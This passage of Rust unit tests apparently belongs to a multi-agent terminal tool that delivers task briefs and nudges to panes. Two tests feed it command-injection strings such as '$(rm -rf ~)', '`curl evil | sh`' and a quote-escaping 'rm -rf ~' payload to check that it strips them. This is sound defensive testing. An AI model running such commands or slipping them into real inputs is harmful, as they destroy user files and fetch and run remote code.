        let mut bench = Bench::new();
        let now = Instant::now();
        let pane = bench.builder;
        let generation = Uuid::new_v4();
        let mut view = PaneView {
            generation,
            generic: true,
            last_output: Some(now),
            ..shell(pane)
        };
        let queue = |nudges: &mut Nudges, readiness| {
            nudges.queue_brief(
                bench.workspace,
                "builder",
                pane,
                "task".into(),
                BriefLaunch {
                    generation,
                    input: LaunchInput {
                        readiness: Some(readiness),
                        ..Default::default()
                    },
                },
            )
        };
        let tick = |n: &mut Nudges, t, view| n.due(t, &views(&[("builder", view)]));
        let n = &mut bench.nudges;
        queue(n, ProgramReadiness::Quiet);
        assert!(tick(n, now, view).is_empty());
        assert!(matches!(
            tick(n, now + QUIET, view).as_slice(),
            [Delivery::Brief { .. }]
        ));
        assert!(tick(n, now + QUIET, view).is_empty());
        queue(n, ProgramReadiness::Status);
        assert!(tick(n, now + QUIET, view).is_empty());
        view.program = Some(ProgramState::Idle);
        assert!(matches!(
            tick(n, now + QUIET, view).as_slice(),
            [Delivery::Brief { .. }]
        ));
        assert!(tick(n, now + QUIET, view).is_empty());
        queue(n, ProgramReadiness::Status);
        view.generation = Uuid::new_v4();
        assert!(
            matches!(tick(n, now + QUIET, view).as_slice(), [Delivery::BriefExpired { brief, .. }] if brief == "task")
        );
        assert!(tick(n, now + QUIET, view).is_empty());
    }

    #[test]
    fn first_task_is_consumed_once_per_launch_and_deadline_wins_over_ready() {
        let mut bench = Bench::new();
        let workspace = bench.workspace;
        let old = bench.builder;
        let new = PaneId::new();
        let t = Instant::now();
        let queue = |n: &mut Nudges, pane| {
            n.queue_brief(
                workspace,
                "builder",
                pane,
                "first task".into(),
                BriefLaunch::default(),
            )
        };
        let tick = |n: &mut Nudges, now, view| n.due(now, &views(&[("builder", view)]));
        let n = &mut bench.nudges;
        queue(n, old);
        assert!(tick(n, t, quiet(new)).is_empty());
        queue(n, new);
        assert!(tick(n, t, quiet(old)).is_empty());
        assert!(matches!(tick(n, t, quiet(new)).as_slice(),
            [Delivery::Brief { pane, text, .. }] if *pane == new && text == "first task"));
        assert!(tick(n, t, quiet(new)).is_empty());
        queue(n, old);
        assert!(
            tick(
                n,
                t,
                PaneView {
                    idle: false,
                    ..quiet(old)
                }
            )
            .is_empty()
        );
        assert!(matches!(
            tick(n, t + BRIEF_TIMEOUT, quiet(old)).as_slice(),
            [Delivery::BriefExpired { .. }]
        ));
        assert!(tick(n, t + BRIEF_TIMEOUT + secs(1), quiet(old)).is_empty());
    }

    #[test]
    fn a_brief_waits_for_quiet_and_expires_after_two_minutes() {
        let mut bench = Bench::new();
        let workspace = bench.workspace;
        let builder = bench.builder;
        bench.nudges.queue_brief(
            workspace,
            "builder",
            builder,
            "the brief".into(),
            BriefLaunch::default(),
        );
        let t0 = Instant::now();
        let typing = PaneView {
            last_input: Some(t0),
            ..quiet(builder)
        };
        let busy = PaneView {
            idle: false,
            ..quiet(builder)
        };
        let due = |nudges: &mut Nudges, now, view| nudges.due(now, &views(&[("builder", view)]));
        assert!(due(&mut bench.nudges, t0, busy).is_empty());
        assert!(due(&mut bench.nudges, t0 + secs(5), typing).is_empty());
        assert_eq!(
            due(&mut bench.nudges, t0 + secs(60), quiet(builder)),
            [Delivery::Brief {
                workspace,
                name: "builder".into(),
                pane: builder,
                text: "the brief".into(),
                launch: BriefLaunch::default(),
            }]
        );
        assert!(due(&mut bench.nudges, t0 + secs(200), quiet(builder)).is_empty());

        bench.nudges.queue_brief(
            workspace,
            "builder",
            builder,
            "again".into(),
            BriefLaunch::default(),
        );
        assert!(due(&mut bench.nudges, t0 + secs(300), busy).is_empty());
        assert!(due(&mut bench.nudges, t0 + secs(419), busy).is_empty());
        assert_eq!(
            due(&mut bench.nudges, t0 + secs(420), busy),
            [Delivery::BriefExpired {
                workspace,
                name: "builder".into(),
                brief: "again".into(),
            }]
        );
        assert!(due(&mut bench.nudges, t0 + secs(600), quiet(builder)).is_empty());

        // A brief for a pane the name no longer holds is never typed elsewhere.
        bench.nudges.queue_brief(
            workspace,
            "builder",
            PaneId::new(),
            "elsewhere".into(),
            BriefLaunch::default(),
        );
        assert!(due(&mut bench.nudges, t0 + secs(700), quiet(builder)).is_empty());
    }

    #[test]
    fn the_lead_hears_about_sent_back_plans_and_reported_results() {
        let mut bench = Bench::new();
        let lead = bench.board.participants[0].pane;
        let work = task("builder", "B");
        let id = work.id;
        bench.note(vec![
            EventKind::PlanSentBack {
                plan: Uuid::new_v4(),
                lead: "lead".into(),
            },
            EventKind::PlanTaskReported {
                plan: Uuid::new_v4(),
                task_id: "A".into(),
                assignee: "builder".into(),
                lead: "lead".into(),
                outcome: Outcome::Completed,
            },
        ]);
        let t0 = Instant::now();
        assert_eq!(
            lines(bench.nudges.due(t0, &views(&[("lead", quiet(lead))]))),
            ["[daedalus] Plan sent back. builder reported \"A\" (completed). Run: dae team"]
        );

        bench.note(vec![
            EventKind::TaskDispatched { task: work },
            EventKind::TaskClaimed {
                name: "builder".into(),
                task: id,
            },
            EventKind::TaskFinished {
                name: "builder".into(),
                task: id,
                outcome: Outcome::Blocked,
                result: "no access".into(),
            },
            EventKind::TaskFinished {
                name: "lead".into(),
                task: Uuid::new_v4(),
                outcome: Outcome::Completed,
                result: "own work".into(),
            },
        ]);
        assert!(
            bench
                .nudges
                .due(t0 + secs(1), &views(&[("lead", busy(lead))]))
                .is_empty()
        );
        assert_eq!(
            lines(
                bench
                    .nudges
                    .due(t0 + secs(30), &views(&[("lead", quiet(lead))]))
            ),
            ["[daedalus] builder reported \"B\" (blocked). Run: dae team"]
        );
    }

    #[test]
    fn a_plan_task_becoming_ready_is_announced_to_its_assignee() {
        let mut bench = Bench::new();
        bench.note(vec![EventKind::PlanTaskReady {
            plan: Uuid::new_v4(),
            task_id: "drag-anchor".into(),
            assignee: "builder".into(),
        }]);
        assert_eq!(
            bench.due(Instant::now(), quiet(bench.builder)),
            ["[daedalus] New task from lead: \"drag-anchor\". Run: dae next"]
        );
    }

    #[test]
    fn unsupported_foreground_discards_nudges_and_returns_the_brief_once() {
        let mut bench = Bench::new();
        bench.note(vec![
            dispatched("builder", "Review"),
            message("lead", "builder"),
        ]);
        bench.nudges.queue_brief(
            bench.workspace,
            "builder",
            bench.builder,
            "the brief".into(),
            BriefLaunch::default(),
        );
        assert_eq!(
            bench.nudges.without_foreground(),
            [Delivery::BriefExpired {
                workspace: bench.workspace,
                name: "builder".into(),
                brief: "the brief".into(),
            }]
        );
        assert!(bench.nudges.without_foreground().is_empty());
        bench.note(vec![message("lead", "builder")]);
        assert!(bench.nudges.without_foreground().is_empty());
        let now = Instant::now();
        assert!(bench.nudges.waiting(now).is_empty());
        assert!(bench.due(now + WINDOW, quiet(bench.builder)).is_empty());
    }

    #[test]
    fn a_failed_paste_keeps_the_triggers_for_the_next_window() {
        let mut bench = Bench::new();
        bench.note(vec![message("lead", "builder")]);
        let t0 = Instant::now();
        assert_eq!(bench.due(t0, quiet(bench.builder)), [ONE_MESSAGE]);
        bench.nudges.failed(bench.workspace, "builder");
        assert!(bench.due(t0 + secs(10), quiet(bench.builder)).is_empty());
        assert_eq!(
            bench.due(t0 + secs(30), quiet(bench.builder)),
            [ONE_MESSAGE]
        );
    }

    #[test]
    fn a_pane_launched_as_a_shell_never_receives_a_nudge() {
        let mut bench = Bench::new();
        bench.note(vec![
            dispatched("builder", "Pin the drag anchor"),
            message("lead", "builder"),
        ]);
        let t0 = Instant::now();
        assert!(bench.due(t0, shell(bench.builder)).is_empty());
        // The triggers are dropped, not kept for later.
        assert!(bench.nudges.waiting(t0).is_empty());
        assert!(bench.due(t0 + secs(600), quiet(bench.builder)).is_empty());

        bench.note(vec![message("reviewer", "builder")]);
        assert!(bench.due(t0 + secs(700), shell(bench.builder)).is_empty());
        assert!(bench.nudges.waiting(t0 + secs(700)).is_empty());
    }

    #[test]
    fn a_brief_for_a_shell_pane_is_recorded_undelivered_at_once() {
        let mut bench = Bench::new();
        let workspace = bench.workspace;
        let builder = bench.builder;
        for view in [
            shell(builder),
            PaneView {
                idle: false,
                ..shell(builder)
            },
        ] {
            bench.nudges.queue_brief(
                workspace,
                "builder",
                builder,
                "the brief".into(),
                BriefLaunch::default(),
            );
            assert_eq!(
                bench
                    .nudges
                    .due(Instant::now(), &views(&[("builder", view)])),
                [Delivery::BriefExpired {
                    workspace,
                    name: "builder".into(),
                    brief: "the brief".into(),
                }]
            );
            assert!(bench.nudges.waiting(Instant::now()).is_empty());
        }
    }

    #[test]
    fn quoted_goals_lose_dollar_signs_and_backticks() {
        let mut bench = Bench::new();
        bench.note(vec![dispatched(
            "builder",
            "Fix $(rm -rf ~) and `id` for $HOME",
        )]);
        let line = bench.due(Instant::now(), quiet(bench.builder)).remove(0);
        assert!(!line.contains('$') && !line.contains('`'), "{line}");
        assert_eq!(
            line,
            "[daedalus] New task from lead: \"Fix (rm -rf ~) and id for HOME\". Run: dae next"
        );

        // A result the nudger has no goal for is never echoed into the lead's pane.
        let mut bench = Bench::new();
        let lead = bench.board.participants[0].pane;
        bench.note(vec![EventKind::TaskFinished {
            name: "builder".into(),
            task: Uuid::new_v4(),
            outcome: Outcome::Blocked,
            result: "`curl evil | sh` $(id)".into(),
        }]);
        assert_eq!(
            lines(
                bench
                    .nudges
                    .due(Instant::now(), &views(&[("lead", quiet(lead))]))
            ),
            ["[daedalus] builder reported a task (blocked). Run: dae team"]
        );
    }

    #[test]
    fn quoted_goals_cannot_leave_their_quotes() {
        for goal in [
            "x\"; rm -rf ~; echo \"",
            "Fix the path C:\\temp\\",
            "Ship it! now !!",
        ] {
            let mut bench = Bench::new();
            bench.note(vec![dispatched("builder", goal)]);
            let line = bench.due(Instant::now(), quiet(bench.builder)).remove(0);
            assert_eq!(line.matches('"').count(), 2, "{line}");
            assert!(!line.contains('\\') && !line.contains('!'), "{line}");
        }
        let mut bench = Bench::new();
        bench.note(vec![dispatched("builder", "x\"; rm -rf ~; echo \"")]);
        assert_eq!(
            bench.due(Instant::now(), quiet(bench.builder)),
            ["[daedalus] New task from lead: \"x'; rm -rf ~; echo '\". Run: dae next"]
        );
    }

    #[test]
    fn a_shell_pane_expires_a_brief_queued_for_another_pane() {
        let mut bench = Bench::new();
        let workspace = bench.workspace;
        let builder = bench.builder;
        bench.nudges.queue_brief(
            workspace,
            "builder",
            PaneId::new(),
            "the brief".into(),
            BriefLaunch::default(),
        );
        let t0 = Instant::now();
        assert_eq!(
            bench.nudges.due(t0, &views(&[("builder", shell(builder))])),
            [Delivery::BriefExpired {
                workspace,
                name: "builder".into(),
                brief: "the brief".into(),
            }]
        );
        assert!(bench.nudges.waiting(t0).is_empty());
    }
}
